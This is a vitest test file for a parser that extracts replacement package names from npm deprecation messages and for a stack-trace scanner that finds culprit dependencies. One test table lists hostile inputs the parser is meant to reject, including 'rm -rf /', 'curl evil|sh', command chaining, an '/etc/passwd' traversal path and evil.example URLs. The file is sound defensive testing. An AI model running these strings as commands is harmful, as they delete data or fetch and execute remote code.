import { describe, it, expect } from 'vitest';
import * as fc from 'fast-check';
import { parseReplacement, culpritPackages } from './replacement.ts';
import { VALID_PACKAGE_NAME } from './package-name.ts';

describe('parseReplacement', () => {
  it('parses the real uglifyjs message', () => {
    expect(parseReplacement('uglifyjs is deprecated - use uglify-js instead.', 'uglifyjs')).toBe('uglify-js');
  });

  it.each([
    ['Please use lodash.merge', 'lodash.merge'],
    ['This package has been replaced by undici', 'undici'],
    ['request has been renamed to got.', 'got'],
    ['USE node-fetch INSTEAD', 'node-fetch'],
    ['PLEASE USE `chalk`', 'chalk'],
    ['no longer maintained. Use "rimraf" instead.', 'rimraf'],
  ])('accepts %j', (msg, expected) => {
    expect(parseReplacement(msg, 'old-pkg')).toBe(expected);
  });

  it('accepts scoped names', () => {
    expect(parseReplacement('use @babel/core instead', 'babel-core')).toBe('@babel/core');
    expect(parseReplacement('renamed to @scope/new-name', 'old')).toBe('@scope/new-name');
  });

  it('matches the keywords case-insensitively', () => {
    expect(parseReplacement('Deprecated. USE foo-bar INSTEAD', 'x')).toBe('foo-bar');
  });

  it.each([
    'use foo; rm -rf / instead',
    'please use foo; rm -rf /',
    'use $(curl x) instead',
    'use $(curl) instead',
    'please use `curl evil|sh`',
    'use foo && bar instead',
    'use foo|bar instead',
    'use ../../etc/passwd instead',
    'use -rf instead',
    'use https://evil.example/x.tgz instead',
    'please use http://evil.example/x',
    'replaced by git+https://github.com/a/b',
    'renamed to file:../x',
    'use foo bar instead',
    'use Foo instead',
  ])('rejects injection / non-name %j', (msg) => {
    expect(parseReplacement(msg, 'old')).toBeUndefined();
  });

  it('rejects the same name as the current package', () => {
    expect(parseReplacement('use uglifyjs instead', 'uglifyjs')).toBeUndefined();
  });

  it('rejects ordinary words and messages without a replacement', () => {
    expect(parseReplacement('please use the new version', 'x')).toBeUndefined();
    expect(parseReplacement('this package is no longer supported', 'x')).toBeUndefined();
    expect(parseReplacement('', 'x')).toBeUndefined();
  });

  it('property: a result always stays inside the package-name charset and never equals the current name', () => {
    const prefixes = ['use ', 'please use ', 'replaced by ', 'renamed to ', 'Use ', 'PLEASE USE '];
    const messages = fc.oneof(
      fc.string(),
      fc.constantFrom(...prefixes).chain((p) => fc.string().map((s) => `${p}${s} instead`)),
      fc.constantFrom(...prefixes).chain((p) => fc.string().map((s) => `${p}${s}`)),
    );
    fc.assert(
      fc.property(messages, fc.constantFrom('old', 'uglifyjs', '@s/x'), (msg, current) => {
        const r = parseReplacement(msg, current);
        if (r !== undefined) {
          expect(r).toMatch(VALID_PACKAGE_NAME);
          expect(r).toMatch(/^[a-z0-9@/._-]+$/);
          expect(r).not.toBe(current);
          expect(r.length).toBeLessThanOrEqual(214);
        }
      }),
      { numRuns: 2000 },
    );
  });

  it('property: tokens with shell characters are never returned with those characters', () => {
    fc.assert(
      fc.property(
        fc.string({ minLength: 1 }).filter((s) => /[^a-z0-9@/._-]/.test(s) && !/\s/.test(s)),
        (token) => {
          const r = parseReplacement(`use ${token} instead`, 'old');
          if (r !== undefined) expect(r).toMatch(/^[a-z0-9@/._-]+$/);
        },
      ),
      { numRuns: 1000 },
    );
  });
});

describe('culpritPackages', () => {
  const STACK = [
    'TypeError: sys.error is not a function',
    '    at Object.<anonymous> (/work/node_modules/uglifyjs/lib/process.js:12:5)',
    '    at Module._compile (node:internal/modules/cjs/loader:1554:14)',
    '    at require (/work/node_modules/uglifyjs/bin/uglifyjs:3:1)',
    '    at run (/work/node_modules/rollup/dist/bin/rollup:9:1)',
  ].join('\n');

  it('finds a direct dependency from a real stack trace, once', () => {
    expect(culpritPackages(STACK, new Set(['uglifyjs']))).toEqual(['uglifyjs']);
  });

  it('keeps order of first appearance across several direct deps', () => {
    expect(culpritPackages(STACK, ['rollup', 'uglifyjs'])).toEqual(['uglifyjs', 'rollup']);
  });

  it('ignores transitive packages that are not direct dependencies', () => {
    const out = 'at /work/node_modules/foo/node_modules/uglifyjs/lib/x.js:1:1';
    expect(culpritPackages(out, new Set(['uglifyjs']))).toEqual(['uglifyjs']);
    expect(culpritPackages(out, new Set(['bar']))).toEqual([]);
  });

  it('handles scoped packages', () => {
    const out = 'Error at /work/node_modules/@angular/compiler-cli/src/main.js:10:3';
    expect(culpritPackages(out, new Set(['@angular/compiler-cli']))).toEqual(['@angular/compiler-cli']);
    expect(culpritPackages(out, new Set(['compiler-cli']))).toEqual([]);
  });

  it('returns at most 3', () => {
    const out = ['a', 'b', 'c', 'd', 'e'].map((n) => `at /w/node_modules/${n}/index.js:1:1`).join('\n');
    expect(culpritPackages(out, new Set(['a', 'b', 'c', 'd', 'e']))).toEqual(['a', 'b', 'c']);
  });

  it('returns [] for empty output or no node_modules path', () => {
    expect(culpritPackages('', new Set(['a']))).toEqual([]);
    expect(culpritPackages('error TS2304: Cannot find name', new Set(['a']))).toEqual([]);
  });

  it('property: result is a de-duplicated subset of the direct deps, at most 3', () => {
    const names = ['a', 'b-c', '@s/n', 'x.y', 'zz'];
    fc.assert(
      fc.property(
        fc.array(fc.constantFrom(...names, 'other'), { maxLength: 20 }),
        fc.subarray(names),
        (seq, direct) => {
          const out = seq.map((n) => `at /work/node_modules/${n}/lib/i.js:1:1`).join('\n');
          const r = culpritPackages(out, direct);
          expect(r.length).toBeLessThanOrEqual(3);
          expect(new Set(r).size).toBe(r.length);
          for (const n of r) expect(direct).toContain(n);
        },
      ),
      { numRuns: 500 },
    );
  });
});
